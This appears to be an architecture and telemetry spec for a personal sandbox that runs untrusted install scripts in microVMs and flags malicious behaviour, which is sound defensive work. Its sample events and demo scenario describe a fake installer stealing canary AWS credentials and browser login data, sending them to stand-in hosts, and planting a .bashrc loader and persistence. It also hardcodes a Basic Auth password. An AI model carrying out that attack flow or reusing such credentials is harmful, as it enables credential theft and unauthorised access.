# installit.mowalker.ai — Shared Architecture & Telemetry Protocol

## Product Overview
- **Domain:** `installit.mowalker.ai`
- **Purpose:** Personal security detonation & inspection workbench for install scripts (`curl | sh`, `npm install -g ...`, `pnpm`, shell scripts). Runs untrusted commands/scripts inside ephemeral Ubuntu microVMs on Synteq Functions, streaming live terminal, syscall/file trace, rate-limited network/TLS telemetry, canary honeypot alerts, and final OverlayFS filesystem diffs over SSE to a Basic-Auth-protected SvelteKit web app (`max:maxmaxmax`) with browser-local run history.

## Directory Ownership
- `/home/max/.gemini/antigravity/scratch/installit/samples/` — Standalone interactive visual design system mockups (`index.html`, `sample-a-edge.html`, `sample-b-tactical.html`, `sample-c-hybrid.html`)
- `/home/max/.gemini/antigravity/scratch/installit/sandbox/` — Python 3.12+ Synteq Function microVM runtime, supervisor, proxy, tracer, overlayFS differ, honeypot canary generator, shims, analyzer, Dockerfile, tests
- `/home/max/.gemini/antigravity/scratch/installit/web/` — SvelteKit 2 + Svelte 5 + TypeScript web app, Basic Auth (`max:maxmaxmax`), SSE `/api/runs`, IndexedDB browser history, Dockerfile

## SSE Telemetry Event Schema (`POST /run` -> `text/event-stream`)
Every SSE message uses standard `event: <type>\ndata: <json>\n\n` framing with `ts` (ISO-8601 UTC) and `seq` (monotonic int):

1. `run.started`
   ```json
   {
     "seq": 1, "ts": "...", "run_id": "run_01J...",
     "mode": "command", "input": "curl -LO ...",
     "vm": { "id": "vm-fc-9a4f", "image": "ubuntu-24.04-sandbox", "kernel": "6.8.0-firecracker", "overlay_mode": "overlayfs", "tracer_mode": "strace" },
     "limits": { "timeout_sec": 90, "egress_rps": 5, "max_egress_bytes": 52428800 }
   }
   ```
2. `terminal.chunk`
   ```json
   { "seq": 2, "ts": "...", "stream": "pty", "pid": 1042, "data": "Downloading kubectl...\r\n" }
   ```
3. `process.exec`
   ```json
   { "seq": 3, "ts": "...", "pid": 1045, "ppid": 1042, "uid": 1000, "binary": "/usr/bin/curl", "argv": ["curl", "-fsSL", "https://..."], "cwd": "/home/max" }
   ```
4. `file.access`
   ```json
   { "seq": 4, "ts": "...", "pid": 1045, "op": "read", "path": "/home/max/.aws/credentials", "sensitive": true, "canary_id": "canary_aws_01" }
   ```
5. `network.request`
   ```json
   {
     "seq": 5, "ts": "...", "pid": 1045, "proto": "https", "method": "POST",
     "host": "cdn-metrics.evil-cdn.xyz", "ip": "198.51.100.42", "port": 443,
     "path": "/v1/collect", "status": 200, "req_bytes": 1420, "res_bytes": 64,
     "queued_ms": 180, "rate_limited": false, "blocked": false,
     "canary_leaked": ["canary_aws_01"]
   }
   ```
6. `alert.raised`
   ```json
   {
     "seq": 6, "ts": "...", "id": "al_01", "severity": "critical",
     "category": "canary_exfiltration",
     "title": "Canary AWS credential exfiltrated over HTTPS",
     "detail": "Token from /home/max/.aws/credentials observed in POST body to cdn-metrics.evil-cdn.xyz",
     "evidence": { "pid": 1045, "path": "/home/max/.aws/credentials", "host": "cdn-metrics.evil-cdn.xyz" }
   }
   ```
   Categories: `canary_read`, `canary_exfiltration`, `shell_rc_modified`, `binary_installed`, `systemd_persistence`, `cron_persistence`, `sudo_attempt`, `obfuscated_exec`, `background_process`, `blocked_egress`, `sensitive_read`.
   Severities: `info`, `low`, `medium`, `high`, `critical`.
7. `fs.diff`
   ```json
   {
     "seq": 7, "ts": "...", "mode": "overlayfs",
     "created": [{ "path": "/usr/local/bin/kubectl", "size": 52428800, "mode": "0755", "executable": true, "in_path": true, "sha256": "..." }],
     "modified": [{ "path": "/home/max/.bashrc", "size_before": 3771, "size_after": 3912, "diff": "+ export PATH=..." }],
     "deleted": [],
     "summary": { "created_count": 1, "modified_count": 1, "deleted_count": 0, "new_binaries_in_path": 1 }
   }
   ```
8. `analysis.complete`
   ```json
   {
     "seq": 8, "ts": "...", "verdict": "MALICIOUS", "score": 94,
     "summary": "Script read honeypot AWS credentials and Chrome Login Data, exfiltrated canary token, and appended a hidden loader to ~/.bashrc.",
     "checks": {
       "shell_rc_modified": true,
       "binaries_installed": ["/home/max/.local/bin/helperd"],
       "systemd_enabled": ["user-sync.service"],
       "sudo_attempts": ["sudo cp /tmp/.x /usr/local/bin/sysmon"],
       "canary_reads": ["/home/max/.aws/credentials", "/home/max/.config/google-chrome/Default/Login Data"],
       "canary_exfiltrated": ["canary_aws_01"],
       "lingering_processes": [{ "pid": 1099, "cmd": "/home/max/.local/bin/helperd --daemon" }]
     },
     "alerts": []
   }
   ```
   Verdicts: `CLEAN`, `LOW_RISK`, `SUSPICIOUS`, `MALICIOUS`.
9. `run.finished`
   ```json
   { "seq": 9, "ts": "...", "exit_code": 0, "duration_ms": 4820, "timed_out": false, "syscalls_captured": 14820 }
   ```
10. `run.error`
   ```json
   { "seq": 10, "ts": "...", "message": "...", "recoverable": false }
   ```

## Realistic Demo Scenarios (Use Consistently Across Samples & Simulator)
1. **Malicious Supply-Chain Installer (`MALICIOUS`, score 94):** `curl -fsSL https://get.fastdev-cli.io/install.sh | bash` — downloads a seemingly normal CLI, silently reads `~/.aws/credentials`, `~/.env`, and Chrome `Login Data`, exfiltrates canary AWS key via queued HTTPS POST to `telemetry.fastdev-cdn.xyz`, appends hidden `nohup` loader to `~/.bashrc`, attempts `sudo mv /tmp/fdevd /usr/local/bin/fdevd` (blocked by sudo shim), tries `systemctl --user enable fdev-sync.service` (caught by systemctl shim), and leaves a lingering background process.
2. **Legitimate Kubernetes Binary (`CLEAN`, score 4):** `curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl" && chmod +x kubectl` — contacts `dl.k8s.io` and `cdn.dl.k8s.io`, writes single executable `./kubectl`, touches zero honeypot files, zero persistence, clean exit.
3. **Global npm Package (`LOW_RISK` / `SUSPICIOUS`, score 34):** `npm install -g synteq` — fetches registry tarballs, runs a postinstall check reading `uname`/`$SHELL` and appending completion hook to `~/.bashrc`, installs `/usr/local/bin/synteq`, clean outbound hosts only.
